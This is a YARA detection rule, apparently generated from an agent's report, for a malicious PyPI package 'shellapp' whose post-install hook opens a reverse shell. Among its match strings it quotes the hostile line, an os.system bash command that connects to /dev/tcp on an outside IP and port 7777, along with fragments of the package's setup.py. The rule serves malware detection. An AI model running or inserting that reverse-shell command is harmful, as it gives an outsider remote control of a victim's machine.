rule CMP198_PyPI_reverse_shell
{
    meta:
        description = "Sinh tu dong tu bao cao agent CMP198 (IOC va ma co bang chung)"
        author = "agent"
        date = "2026-12-31"
        hash = "ffbfe5c3abcc27b3d417380e17962c1d28765c69a59718790bf39c74a983d0a1"
        package = "shellapp==0.1.0"
        behavior = "reverse_shell"
    strings:
        $ioc0 = "114.116.119.253" ascii wide nocase
        $ioc0_b64 = "114.116.119.253" base64
        $near0 = "os.system(\"bash -c 'bash -i >& /dev/tcp/114.116.119.253/7777 <&1" ascii
        $near1 = "install.run(self)" ascii
        $near2 = "name='shellapp'," ascii
        $near3 = "\"\"\"Custom installation command to run custom code after install." ascii
        $near4 = "version='0.1.0'," ascii
        $near5 = "description='A brief description of your package'," ascii
        $near6 = "author='boogipop'," ascii
        $near7 = "author_email='your.email@example.com'," ascii
    condition:
        filesize < 2MB and (any of ($ioc*) or 6 of ($near*))
}
